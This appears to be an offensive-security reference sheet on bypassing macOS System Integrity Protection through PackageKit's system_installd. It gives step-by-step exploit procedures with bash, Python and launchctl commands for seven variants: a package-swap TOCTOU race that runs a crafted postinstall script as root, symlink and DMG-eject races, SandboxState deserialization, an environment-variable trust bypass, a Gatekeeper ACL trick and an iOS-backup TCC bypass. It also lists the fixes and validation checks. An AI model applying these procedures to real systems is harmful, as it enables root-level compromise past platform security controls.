# macOS PackageKit SIP Bypass

`system_installd` carries `com.apple.rootless.install.heritable` → child processes inherit SIP-bypass privileges. Primary attack surfaces: installer script execution, TOCTOU races in file verification, sandbox state deserialization.

## Indicators

- `system_installd` runs w/ `com.apple.rootless.install.heritable`; children inherit SIP-bypass
- PackageKit double-fetch: `xar_open_digest_verify` for signature verification, separate `open()` for script/payload extraction — second call not re-verified
- `/tmp/PKInstallSandbox.XXXXXX` (from `mkdtemp`) not SIP-protected → symlink races
- `SandboxState` files on DMG volumes not SIP-restricted → deserialize to reconstruct `PKInstallSandbox` objects
- `__OSINSTALL_ENVIRONMENT=1` bypasses scripts-directory trust checks in older `system_installd`
- `AppleMobileBackup` `--root` flag redirected backup output outside TCC-protected dirs

---

## Variant 1: TOCTOU Double/Triple Fetch Race (SIP Bypass via PKG Swap)

Extraction flow opens PKG with `open()` after BOM verification (no re-verification):

```
PKExtractInstallOperation:
  1. _extractBomForPackageSpecifier    → xar_open_digest_verify (safe)
  2. _extractScriptsForPackageSpecifier → initWithArchivePath:offset: → open() (VULNERABLE)
  3. _extractPayloadForPackageSpecifier → same open() (triple fetch)
```

**Step 1 — Craft malicious PKG:**

```bash
pkgutil --expand /Volumes/Pro\ Video\ Formats/ProVideoFormats.pkg /tmp/ProVideoFormats
rm -rf /tmp/ProVideoFormats/MXFPlugIns.pkg/Scripts/*
echo '#!/bin/bash' > /tmp/ProVideoFormats/MXFPlugIns.pkg/Scripts/postinstall
echo 'touch /Library/Apple/sip_bypass' >> /tmp/ProVideoFormats/MXFPlugIns.pkg/Scripts/postinstall
chmod +x /tmp/ProVideoFormats/MXFPlugIns.pkg/Scripts/postinstall
```

**Step 2 — Match script offset (gzip magic must land at same offset as original PKG):**

```python
import os
while True:
    os.system('pkgutil --flatten /tmp/ProVideoFormats /tmp/ProVideoFormats.fake.pkg')
    f = open('/tmp/ProVideoFormats.fake.pkg', 'rb')
    f.seek(scriptsOffsetInPkg)
    if f.read(4) == b'\x1f\x8b\x08\x00':  # gzip magic
        break
    f.close()
```

**Step 3 — Race swap:**

```
1. Begin installing original signed PKG
2. After BOM extraction (safe), swap file:
   mv /path/to/original.pkg /tmp/original.pkg.bak
   cp /tmp/ProVideoFormats.fake.pkg /path/to/original.pkg
3. system_installd extracts scripts from malicious PKG via double fetch
4. Restore original: mv /tmp/original.pkg.bak /path/to/original.pkg
5. Malicious postinstall executes in SIP-bypass context as root
```

Fix: streaming verification via `IASInputStream` — computes digest in real-time during extraction, compares against expected value from trusted XAR handle.

---

## Variant 2: Install Sandbox Symlink Race

`/tmp/PKInstallSandbox.XXXXXX` not SIP-protected; can be swapped via symlink before scripts execute:

```
1. Monitor for creation of /tmp/PKInstallSandbox.XXXXXX (filesystem event monitoring)
2. Replace dir w/ symlink → attacker-controlled path (e.g., /tmp/fakebox)
3. Scripts land in attacker-controlled path; remove symlink, recreate original dir
4. Plant malicious payload at PKInstallSandbox.XXXXXX/Scripts/pkgid.XXXXXX/postinstall
5. system_installd executes payload in SIP-bypass context
```

Fix: `OpenPath` w/ restricted sandbox paths for Apple-signed packages.

---

## Variant 3: SandboxState Deserialization Hijack

`SandboxState` on DMG volumes not SIP-restricted → deserialize to reconstruct `PKInstallSandbox` → hijack `_cleanupPaths` → arb SIP-protected path deletion. Triggers on cleanup even for failed installs.

Fix: `PKSIPFullyProtectedPath` check requires `SandboxState` in trusted location before deserialization.

---

## Variant 4: DMG Eject Race Condition

Volume path check determining XPC isolation use → race: eject DMG at right moment → check returns root volume instead → bypass XPC isolation. Must be implemented in C (shell scripts too slow).

```
1. Create + mount DMG at /tmp/.exploit
2. Install Apple-signed pkg to DMG
3. Once PKInstallSandboxManager-SystemSoftware created, eject (kill diskimages-helper)
4. Install Sandbox Path now on root volume (SIP-restricted)
5. Mount new DMG over /tmp/.exploit, recreate scripts dir → overlaps restricted path
6. Plant payload script, wait for execution
```

Fix: checks scripts dir via `rootless_check_trusted_fd` w/ `O_SYMLINK` before launching scripts.

---

## Variant 5: `__OSINSTALL_ENVIRONMENT` SIP Bypass

```bash
sudo launchctl stop com.apple.system_installd
sudo launchctl setenv __OSINSTALL_ENVIRONMENT 1
sudo launchctl start com.apple.system_installd
# Install any Apple-signed PKG to untrusted DMG, modify postinstall directly
```

Fix: replaced env var check w/ `os_variant_is_basesystem` API (not externally influenceable).

---

## Variant 6: Gatekeeper Bypass via AppleDouble ACL

See also: `macos-code-signing-bypass.md` Variant 1. AppleDouble `._` sidecar w/ `com.apple.acl.text = "everyone deny write,writeattr,writeextattr,writesecurity,chown"` → prevents quarantine attr write → Gatekeeper skips enforcement.

```bash
xattr -l <file>  # verify quarantine absent
```

---

## Variant 7: iOS Backup Path Redirection for TCC Bypass

```bash
system_profiler SPUSBDataType | sed -n -E -e '/(iPhone|iPad)/,/Serial/s/ *Serial Number: *(.+)/\1/p'
/Library/Apple/System/Library/PrivateFrameworks/MobileDevice.framework/Versions/A/AppleMobileDeviceHelper.app/Contents/Resources/AppleMobileBackup \
  -b --target "DEVICE-UDID" --root /tmp/
```

Alternatives if `--root` removed: call `_DLSetRootDirectory` from `DeviceLink.framework` directly; or copy older binary (e.g., Monterey) onto newer release (AMFI may not enforce version-gating on utilities).

---

## Validation

```bash
# Verify entitlement
codesign -d --entitlements :- /usr/libexec/system_installd | grep rootless.install

# Check quarantine
xattr -l <downloaded-file>

# Monitor child process execution
eslogger exec | grep -i installd

# Confirm SIP-bypass write
ls -la /Library/Apple/sip_bypass

# Detect __OSINSTALL_ENVIRONMENT
sudo launchctl print system/com.apple.system_installd | grep OSINSTALL

# Watch DMG mount/unmount (Variant 4)
log stream --predicate 'subsystem == "com.apple.DiskImages"' --info
```

---

## Key Takeaways

- Double-fetch in privileged daemons = recurring macOS class; any daemon verifying file then re-reading from disk w/o re-verification = TOCTOU candidate
- `com.apple.rootless.install.heritable` transitive → compromising `system_installd` input pipeline grants SIP bypass to attacker-controlled children
- Incomplete TOCTOU fix addressing only BOM extraction while leaving script+payload extraction unfixed = double/triple fetch regression
- TCC and Gatekeeper bypassable through auxiliary installer utilities accepting user-controlled paths or archives w/ attacker-controlled metadata
- Binary version transplanting can reintroduce patched flags if AMFI doesn't enforce version-gating on utilities
